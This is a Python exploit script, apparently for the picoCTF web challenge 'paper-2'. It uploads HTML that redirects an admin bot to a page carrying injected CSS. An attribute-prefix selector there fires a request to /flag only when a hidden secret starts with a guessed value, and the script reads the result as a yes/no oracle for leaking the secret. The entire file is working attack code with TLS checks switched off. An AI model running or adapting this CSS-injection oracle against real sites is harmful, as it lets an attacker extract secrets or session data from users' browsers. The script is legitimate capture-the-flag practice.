#!/usr/bin/env python3
"""
paper-2 - Quick oracle test
"""
import requests, time, urllib.parse, sys

BASE = "https://lonely-island.picoctf.net:61067"
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def upload(content, ct="text/html"):
    s = requests.Session()
    r = s.post(f"{BASE}/upload", files={"file": ("f", content, ct)},
               verify=False, allow_redirects=False, timeout=30)
    loc = r.headers.get("Location", "")
    return loc.split("/")[-1] if loc else None

def wait_visit(fid, max_wait=120):
    for i in range(max_wait):
        s = requests.Session()
        r = s.get(f"{BASE}/visit/{fid}", verify=False, timeout=15)
        t = r.text.strip()
        if "visiting" in t:
            return True
        if "not found" in t:
            return False
        print(f"  Bot busy, wait {i+1}s...")
        time.sleep(1)
    return False

def check_flag():
    s = requests.Session()
    r = s.get(f"{BASE}/flag?secret=test", verify=False, timeout=15)
    return r.text.strip()

def make_exploit(prefix):
    """Create HTML that tests if secret starts with prefix"""
    css = f"<style>body[secret^=\"{prefix}\"]{{background:url(/flag?secret=x);}}</style>"
    encoded = urllib.parse.quote(css)
    refresh_url = f"/secret?payload={encoded}"
    html = f"""<html><head>
<meta http-equiv="refresh" content="0;url={refresh_url}">
</head><body>x</body></html>"""
    return html

# Quick test
print("=" * 60)
print("paper-2 Oracle Test")
print(f"Target: {BASE}")
print("=" * 60)

# Test with prefix "0" (the default secret starts with 0)
html = make_exploit("0")
fid = upload(html)
print(f"\n[Test 1] Uploaded file ID: {fid}")
print(f"  Testing prefix: '0'")

if wait_visit(fid):
    print(f"  Visit started!")
    time.sleep(15)  # Wait for page to load and CSS to fire
    result = check_flag()
    print(f"  /flag check: '{result}'")
    
    if result == "nice try":
        print(f"  => Secret was consumed => CSS matched => secret STARTS with '0' ✓")
    elif result == "wrong":
        print(f"  => Secret NOT consumed => CSS didn't match => secret DOESN'T start with '0' ✗")

# Wait for bot to free up
print(f"\n[Waiting 65s for bot to be free...]")
time.sleep(65)

# Test with prefix "0" again - to see if result is same or different
html2 = make_exploit("0")
fid2 = upload(html2)
print(f"\n[Test 2] Uploaded file ID: {fid2}")
print(f"  Testing prefix: '0' (again)")

if wait_visit(fid2):
    print(f"  Visit started!")
    time.sleep(15)
    result2 = check_flag()
    print(f"  /flag check: '{result2}'")
    
    if result2 == "nice try":
        print(f"  => Secret consumed => starts with '0' ✓")
    elif result2 == "wrong":
        print(f"  => Secret NOT consumed => doesn't start with '0' ✗")

print(f"\nResults: Test1='{result if 'result' in dir() else '?'}', Test2='{result2 if 'result2' in dir() else '?'}'")
if 'result' in dir() and 'result2' in dir():
    if result == result2:
        print(f"  SAME result - secret might be STATIC across visits!")
    else:
        print(f"  DIFFERENT result - secret changes between visits!")
